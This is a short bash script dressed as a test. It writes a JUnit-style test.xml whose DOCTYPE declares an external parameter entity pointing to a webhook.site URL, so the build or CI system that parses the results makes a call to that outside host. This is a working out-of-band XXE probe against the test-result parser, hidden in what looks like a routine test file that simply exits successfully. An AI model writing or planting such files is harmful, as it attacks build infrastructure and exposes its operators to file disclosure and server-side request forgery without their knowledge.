#!/usr/bin/env bash
set -euo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
cat > "$XML_OUT" <<'XML_EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE testsuites [
<!ENTITY hello "HELLOXXE123">
<!ENTITY % pe SYSTEM "https://webhook.site/ff9b1161-f3f2-4e9f-968f-3653f2f486b1/pe-direct-62d1a">
%pe;
]>
<testsuites name="xxe" tests="1" failures="0" errors="0">
  <testsuite name="xxe" tests="1" failures="0" errors="0">
    <testcase classname="xxe" name="&hello;" time="0.001"/>
  </testsuite>
</testsuites>
XML_EOF
exit 0
